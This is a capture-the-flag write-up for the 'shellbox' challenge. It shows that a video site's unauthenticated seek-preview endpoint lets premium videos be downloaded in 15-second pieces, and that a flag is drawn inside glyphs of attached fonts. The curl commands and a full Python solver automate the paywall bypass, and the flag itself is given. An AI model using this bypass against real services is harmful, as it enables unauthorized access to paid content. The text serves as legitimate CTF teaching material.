# shellbox — bypassing the paywall and reading what the fonts hide

shellbox is a misc challenge (id 122, 500 pts, dynamic) by author y8w3ly, reachable at `https://misc-shellbox.challenges.bsides.shellmates.club`. The service presents itself as a small video streaming platform with a premium tier. The statement warns us that free videos play normally, premium videos are locked behind a subscription paywall, and we need to find a way around it to recover what those videos are hiding. The expected flag is `shellmates{guessy_nah?}`.

## A paywall that only lives in the browser

Two goals stand out behind the description: get past the paywall to reach the premium videos, then recover what they hide, meaning extract the flag from a video that probably does not display it directly on screen. Clicking the "Subscribe" button only shows a client-side toast saying `Payments are disabled in this demo`. There is no payment to intercept: either all the authorization logic lives on the server, or it is badly split between the front end and the server.

The landing page loads `/static/app.js`, and two endpoints immediately stand out:

- `GET /api/videos`, which returns the catalog with `id`, `title`, `duration_seconds`, `premium` and `thumbnail_url` for each entry;
- `/video/{id}/stream`, used by the player for free videos.

A quick `curl` on the catalog lists 9 videos, 3 of which have `"premium": true`:

| Title | ID | Duration | Premium |
|---|---|---:|---|
| The Vault: Director's Cut | `7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77` | 48 s | yes |
| Aurora: Behind the Scenes | `c2a8e5d1-3f7b-4c9a-a4e6-8d1b2f5c7a88` | 33 s | yes |
| The Secret Signal | `6b3d9f7a-1e5c-4a2d-b7f8-4c9e1a3d6b99` | 51 s | yes |

As expected, requesting the full stream of a premium video is refused by the server:

```http
HTTP/1.1 403 Forbidden
content-type: application/json

{"error":"Premium subscription required"}
```

Nothing unusual so far. But reading `app.js` reveals an `attachHoverPreview()` function attached to **every** video card, premium cards included. When the mouse hovers over a card, the front end picks a random 15-second window and calls:

```js
fetch(`/video/seek-preview/${encodeURIComponent(video.id)}`, {
  method: "GET",
  headers: {
    "X-Seek-Start": String(start),
    "X-Seek-End": String(end)
  },
  ...
});
```

So the server did not only expose a full-stream endpoint: it also has a **preview** route returning a 15-second excerpt, and the front end calls it for everyone without any subscription token.

## The preview endpoint does not ask for a subscription

We test the route on the first premium video:

```bash
curl -sk -D - -o preview.webm \
  -H 'X-Seek-Start: 0' -H 'X-Seek-End: 15' \
  https://misc-shellbox.challenges.bsides.shellmates.club/video/seek-preview/7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77
```

The answer is a perfectly ordinary 200:

```http
HTTP/1.1 200 OK
x-video-duration: 48
x-preview-start: 0
x-preview-end: 15
cache-control: no-store
content-type: video/webm
content-length: 465786
```

The excerpt is indeed served for a premium video, and the server even returns the total duration in `x-video-duration`, which makes slicing easier. The only visible safeguard is the interval size. If we ask for more than 15 seconds:

```bash
curl -sk -H 'X-Seek-Start: 0' -H 'X-Seek-End: 48' \
  https://misc-shellbox.challenges.bsides.shellmates.club/video/seek-preview/7f4c2b1e-9d3a-4e6f-b8c2-1a5d9e7f3c77
# {"error":"Preview interval must not exceed 15 seconds"}
```

And an inconsistent interval gives:

```json
{"error":"Invalid preview interval: require 0 <= start < end"}
```

But nothing stops us from requesting **every** consecutive 15-second window. For a 51-second video, we simply chain `0 → 15`, `15 → 30`, `30 → 45` and `45 → 51`. This reconstructs each premium video in full, piece by piece: the 15-second limit is a feature constraint, not a security boundary.

The challenge's `solve.py` automates this retrieval for all 3 premium videos:

```bash
python3 /home/marouane/Downloads/bsidesCTF/challenges/misc/shellbox/solve.py
```

The output looks like this:

```text
[*] 3 videos premium dans le catalogue
[*] The Vault: Director's Cut (7f4c2b1e-..., 48 s)
    4 morceaux telecharges via /video/seek-preview
[*] Aurora: Behind the Scenes (c2a8e5d1-..., 33 s)
    3 morceaux telecharges via /video/seek-preview
[*] The Secret Signal (6b3d9f7a-..., 51 s)
    4 morceaux telecharges via /video/seek-preview
```

## What the premium videos actually carry

Once the chunks are local, we do not just watch the picture: we inspect the container with `ffprobe`. For *The Vault* and *Aurora*, we only find two ordinary tracks, VP9 for video and Opus for audio. Running OCR on the frames and examining the audio spectrograms reveals nothing special: these are ordinary ambient videos.

Each chunk of *The Secret Signal*, however, embeds extra tracks:

```text
[STREAM]
codec_name=vp9
codec_type=video

[STREAM]
codec_name=opus
codec_type=audio

[STREAM]
codec_name=ass
codec_type=subtitle
TAG:language=eng
TAG:title=Signal transcript

[STREAM]
codec_name=ttf
codec_type=attachment
TAG:filename=ShellboxBlank.ttf
TAG:mimetype=application/x-truetype-font

[STREAM]
codec_name=ttf
codec_type=attachment
TAG:filename=ShellboxSignal1.ttf
TAG:mimetype=application/x-truetype-font
```

The file's `DESCRIPTION` field repeats the riddle:

> An isolated relay station picks up a transmission it was never meant to
> receive. **Some signals only make sense in the right type.**

That last hint is a pun on *type*: the signal has to be read in the right **typeface**, and more broadly in the right kind of track. The following chunks contain the same pair of fonts, with `ShellboxSignal2.ttf`, `ShellboxSignal3.ttf` and `ShellboxSignal4.ttf`.

### The subtitle and the "Blank" font

Extracting the subtitle from the first chunk is straightforward:

```bash
ffmpeg -y -i seg_000_015.webm -map 0:s:0 -c:s copy seg_000_015.ass
```

The ASS file notably contains:

```ini
[V4+ Styles]
Style: Default,Shellbox Blank,28,&H00FFFFFF,...,1,2,0,2,10,10,36,1

[Events]
Dialogue: 0,0:00:03.01,0:00:09.01,Default,,0,0,0,,X
```

The subtitle therefore displays the character `X` between 3 and 9 seconds using the `Shellbox Blank` font. Opening that font with `fontTools` makes it clear that it is a copy of DejaVu Sans whose glyphs have all been emptied:

```python
from fontTools.ttLib import TTFont
ft = TTFont("ShellboxBlank.ttf")
print(ft["maxp"].numGlyphs)          # 6253
g = ft["glyf"][ft.getBestCmap()[ord("X")]]
print(g.numberOfContours)            # 0  -> le glyphe X est vide
```

The subtitle `X` therefore draws nothing: it is a trail deliberately made invisible in the player.

### The X glyph in the "Signal" fonts draws the flag

Each chunk also attaches a `ShellboxSignalN.ttf` font, tiny at about 1.2 KB. Opening it with `fontTools`:

```python
from fontTools.ttLib import TTFont
ft = TTFont("ShellboxSignal1.ttf")
print(ft.getGlyphOrder())            # ['.notdef', 'X']
print(ft.getBestCmap())              # {88: 'X'}
g = ft["glyf"]["X"]
print(g.numberOfContours, g.xMax)    # 7 6584   (largeur de l'avance : 6758)
```

Unlike the *Blank* font, the `X` glyph in `ShellboxSignalN` is full of contours. It does not represent a single letter: it is a giant glyph holding several characters side by side, and the total advance width (`hmtx`) is huge (~6758 units for a 2048 em). Rendering the character `X` with each of these fonts and concatenating the images in chunk order reveals the message:

![Rendering of the X glyph with the four ShellboxSignal fonts](img/bsides/shellbox-signal-fonts.png)

To decode it automatically, `solve.py` avoids OCR, which easily confuses `u` with `Y` and `s` with `5`. It relies on the fact that the contours of the `ShellboxSignal` fonts are exact copies of DejaVu Sans glyphs, merely translated horizontally:

```python
# Principe (voir solve.py pour la version complète)
# 1. On extrait les contours du glyphe 'X' de la police signal.
# 2. On regroupe les contours qui se chevauchent en x : chaque groupe = un caractère.
# 3. Pour chaque groupe, on compare l'ensemble des points (relatifs à x_min)
#    à ceux des glyphes de DejaVuSans.ttf.
# 4. On lit le caractère correspondant dans la cmap.
```

The four chunks give:

| Chunk | Font | Drawn text |
|---|---|---|
| 0–15 s | `ShellboxSignal1.ttf` | `shellm` |
| 15–30 s | `ShellboxSignal2.ttf` | `ates{g` |
| 30–45 s | `ShellboxSignal3.ttf` | `uessy_` |
| 45–51 s | `ShellboxSignal4.ttf` | `nah?}` |

Concatenating them in chronological order gives `shellm + ates{g + uessy_ + nah?} = shellmates{guessy_nah?}`.

## The solving script

The complete solver below fetches the catalog, downloads each premium video in 15-second windows, extracts attachments and subtitles, then decodes the glyphs by comparing their contours to DejaVu Sans. It also checks that the reconstructed text contains a flag in the `shellmates{...}` format.

```python
#!/usr/bin/env python3
"""
shellbox (BSides Algiers 2k26, misc, id 122) — solveur

Principe :
  1. Le catalogue /api/videos expose les vidéos premium et leur duree.
  2. /video/<id>/stream renvoie 403 pour les videos premium, MAIS
     /video/seek-preview/<id> ne verifie pas l'abonnement : il suffit de
     demander des fenetres de 15 s (limite imposee par le serveur) pour
     recuperer l'integralite de chaque video premium.
  3. Une des videos premium ("The Secret Signal") transporte des pistes
     invisibles dans le player : un sous-titre ASS ("Signal transcript",
     texte "X" dans une police volontairement vide) et des polices TTF
     attachees (ShellboxBlank.ttf + ShellboxSignal1..4.ttf, une par chunk).
  4. Le glyphe "X" de chaque police ShellboxSignal dessine en realite une
     partie du flag, avec les contours exacts de DejaVu Sans. On decode
     chaque glyphe en comparant ses contours a ceux de DejaVuSans.ttf, puis
     on concatene les morceaux dans l'ordre des chunks.

Dependances : requests, fontTools, Pillow, ffmpeg/ffprobe, DejaVuSans.ttf.
Usage : python3 solve.py
"""

import json
import os
import re
import string
import subprocess
import sys
import tempfile
import urllib3
import requests

from fontTools.ttLib import TTFont

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = os.environ.get("SHELLBOX_URL", "https://misc-shellbox.challenges.bsides.shellmates.club")
CHUNK_SECONDS = 15  # limite serveur : "Preview interval must not exceed 15 seconds"
TIMEOUT = 30


def fetch_catalog(session):
    r = session.get(f"{BASE}/api/videos", headers={"Accept": "application/json"}, timeout=TIMEOUT)
    r.raise_for_status()
    return r.json()


def download_premium_chunks(session, video, outdir):
    """Recupere une video premium morceau par morceau via seek-preview."""
    vid = video["id"]
    duration = int(video.get("duration_seconds") or video.get("duration") or 0)
    chunks = []
    for start in range(0, duration, CHUNK_SECONDS):
        end = min(start + CHUNK_SECONDS, duration)
        r = session.get(
            f"{BASE}/video/seek-preview/{vid}",
            headers={"X-Seek-Start": str(start), "X-Seek-End": str(end)},
            timeout=TIMEOUT,
        )
        if r.status_code != 200:
            raise RuntimeError(f"seek-preview {vid} [{start},{end}] -> HTTP {r.status_code}: {r.text[:200]}")
        path = os.path.join(outdir, f"{vid}_seg_{start:03d}_{end:03d}.webm")
        with open(path, "wb") as f:
            f.write(r.content)
        chunks.append({"start": start, "end": end, "path": path, "size": len(r.content)})
    return chunks


def ffprobe_streams(path):
    out = subprocess.check_output(
        [
            "ffprobe", "-v", "error", "-show_entries",
            "stream=index,codec_type,codec_name:stream_tags=filename,title",
            "-of", "json", path,
        ],
        text=True,
    )
    return json.loads(out).get("streams", [])


def extract_tracks(path, workdir, tag):
    """Extrait le sous-titre et les pieces jointes (polices) d'un WebM."""
    streams = ffprobe_streams(path)
    subtitles = [s for s in streams if s.get("codec_type") == "subtitle"]
    attachments = [s for s in streams if s.get("codec_type") == "attachment"]
    result = {"subtitles": [], "attachments": []}

    if subtitles:
        ass_path = os.path.join(workdir, f"{tag}.ass")
        subprocess.run(
            ["ffmpeg", "-y", "-loglevel", "error", "-i", path, "-map", "0:s:0", "-c:s", "copy", ass_path],
            check=True,
        )
        result["subtitles"].append(ass_path)

    # ffmpeg attend un nom de fichier de sortie pour -dump_attachment:t:N
    for idx, stream in enumerate(attachments):
        filename = (stream.get("tags") or {}).get("filename") or f"attachment_{idx}.bin"
        out_path = os.path.join(workdir, f"{tag}_t{idx}_{os.path.basename(filename)}")
        subprocess.run(
            [
                "ffmpeg", "-y", "-loglevel", "error",
                "-dump_attachment:t:%d" % idx, out_path,
                "-i", path, "-f", "null", "-",
            ],
            check=True,
        )
        result["attachments"].append({"filename": filename, "path": out_path})
    return result


# ---------------------------------------------------------------------------
# Decodage des polices "signal"
# ---------------------------------------------------------------------------

def find_dejavu_sans():
    candidates = [
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        "/usr/share/fonts/dejavu/DejaVuSans.ttf",
    ]
    for p in candidates:
        if os.path.isfile(p):
            return p
    try:
        p = subprocess.check_output(["fc-match", "-f", "%{file}", "DejaVu Sans"], text=True).strip()
        if p and os.path.isfile(p):
            return p
    except Exception:
        pass
    raise FileNotFoundError("DejaVuSans.ttf introuvable (necessaire pour identifier les glyphes)")


def contours_of(font, glyph_name, min_points=2):
    """Retourne les contours d'un glyphe simple sous forme de listes de points."""
    g = font["glyf"][glyph_name]
    if g.numberOfContours <= 0:
        return []
    coords = list(g.coordinates)
    contours, start = [], 0
    for end in g.endPtsOfContours:
        pts = [(int(x), int(y)) for x, y in coords[start:end + 1]]
        if len(pts) >= min_points:  # DejaVu contient parfois des contours a 1 point
            contours.append(pts)
        start = end + 1
    return contours


def contour_group_key(contours, x_min):
    """Signature invariant par translation horizontale / ordre des contours."""
    return tuple(sorted(
        (frozenset((x - x_min, y) for x, y in c) for c in contours),
        key=lambda s: (min(p[0] for p in s), min(p[1] for p in s)),
    ))


def build_reference_db(dejavu_path):
    ref = TTFont(dejavu_path)
    cmap = ref.getBestCmap()
    chars = string.ascii_letters + string.digits + "{}_?!@#$%^&*()-+=[]:;,.~"
    db = {}
    for ch in chars:
        gname = cmap.get(ord(ch))
        if not gname or gname not in ref["glyf"]:
            continue
        cs = contours_of(ref, gname)
        if not cs:
            continue
        xmin = min(x for c in cs for x, y in c)
        db.setdefault(contour_group_key(cs, xmin), []).append(ch)
    return db


def split_glyph_into_chars(contours):
    """Regroupe les contours par personnage (les contours d'un meme glyphe se chevauchent en x)."""
    boxes = [(min(x for x, y in c), max(x for x, y in c)) for c in contours]
    order = sorted(range(len(contours)), key=lambda i: boxes[i][0])
    groups, cur, cur_max = [], [], None
    for i in order:
        xmin, xmax = boxes[i]
        if cur and xmin > cur_max:
            groups.append(cur)
            cur, cur_max = [], None
        cur.append(contours[i])
        cur_max = xmax if cur_max is None else max(cur_max, xmax)
    if cur:
        groups.append(cur)
    return groups


def decode_signal_font(ttf_path, ref_db):
    """Decode la chaine dessinee dans le glyphe 'X' d'une police ShellboxSignal."""
    ft = TTFont(ttf_path)
    if "X" not in ft.getGlyphOrder():
        return ""
    contours = contours_of(ft, "X")
    if not contours:
        return ""  # police "blank" : glyphe X vide

    out = ""
    for grp in split_glyph_into_chars(contours):
        xmin = min(x for c in grp for x, y in c)
        candidates = ref_db.get(contour_group_key(grp, xmin))
        if not candidates:
            raise ValueError(f"Glyphe inconnu dans {ttf_path} (xmin={xmin})")
        out += candidates[0]
    return out


def main():
    session = requests.Session()
    session.headers["User-Agent"] = "shellbox-solver/1.0"

    workdir = tempfile.mkdtemp(prefix="shellbox_", dir="/tmp/opencode")
    print(f"[*] Dossier de travail : {workdir}")

    catalog = fetch_catalog(session)
    premium = [v for v in catalog if v.get("premium")]
    print(f"[*] {len(premium)} videos premium dans le catalogue")

    ref_db = build_reference_db(find_dejavu_sans())
    flag_parts = []

    for video in premium:
        print(f"[*] {video['title']} ({video['id']}, {video['duration_seconds']} s)")
        vdir = os.path.join(workdir, video["id"])
        os.makedirs(vdir, exist_ok=True)
        chunks = download_premium_chunks(session, video, vdir)
        print(f"    {len(chunks)} morceaux telecharges via /video/seek-preview")

        # On traite les morceaux dans l'ordre chronologique.
        chunks.sort(key=lambda c: c["start"])
        for c in chunks:
            tag = f"seg_{c['start']:03d}_{c['end']:03d}"
            tracks = extract_tracks(c["path"], vdir, tag)
            if tracks["subtitles"]:
                print(f"    [+] {tag}: sous-titre extrait -> {os.path.basename(tracks['subtitles'][0])}")
            for att in tracks["attachments"]:
                text = ""
                try:
                    text = decode_signal_font(att["path"], ref_db)
                except Exception as exc:  # police non-TTF ou glyphe absent
                    print(f"    [!] {att['filename']}: {exc}")
                if text:
                    print(f"    [+] {tag}: {att['filename']} -> {text!r}")
                    flag_parts.append(text)
                else:
                    print(f"    [.] {tag}: {att['filename']} (glyphe X vide)")

    full_text = "".join(flag_parts)
    print(f"\n[*] Texte reconstruit : {full_text}")
    m = re.search(r"shellmates\{[^}]+\}", full_text)
    if not m:
        print("[-] Aucun flag au format shellmates{...} trouve")
        sys.exit(1)
    flag = m.group(0)
    print(f"[+] FLAG : {flag}")

    # Trace de verification : on sauvegarde le texte reconstruit et les morceaux.
    with open(os.path.join(workdir, "recovered_flag.txt"), "w") as f:
        f.write(flag + "\n")
    print(f"[*] Artefacts conserves dans {workdir}")


if __name__ == "__main__":
    main()
```

One practical tooling note is worth mentioning: `ffmpeg -f concat -c copy` fails to remux the chunks of *The Secret Signal* into WebM, because that format only accepts VP8/VP9/AV1, Vorbis/Opus and WebVTT, not ASS subtitles or TTF attachments. You therefore have to process each chunk separately, or remux only video and audio into an MKV (`-map 0:v -map 0:a -f matroska`).

## The flag

The flag `shellmates{guessy_nah?}` is cross-checked in several ways: it is reconstructed from the 4 fonts extracted from the 4 successive chunks of *The Secret Signal*, each glyph is identified by exact contour matching against DejaVu Sans, and the visual rendering of the 4 concatenated fonts reads unambiguously. The format follows the `shellmates{...}` prefix with balanced braces. The videos *The Vault* and *Aurora* contain no other hidden track (only VP9 + Opus), and the audio beeps in *The Secret Signal* are just a repeating pattern of three tones (880 Hz, 1180 Hz, 980 Hz), not an encoding.

The `guessy_nah?` content is very likely a nod from the author: "guessy? nah" — in other words, this was not a guessing challenge, you just had to look at the right kind of track.

```text
shellmates{guessy_nah?}
```
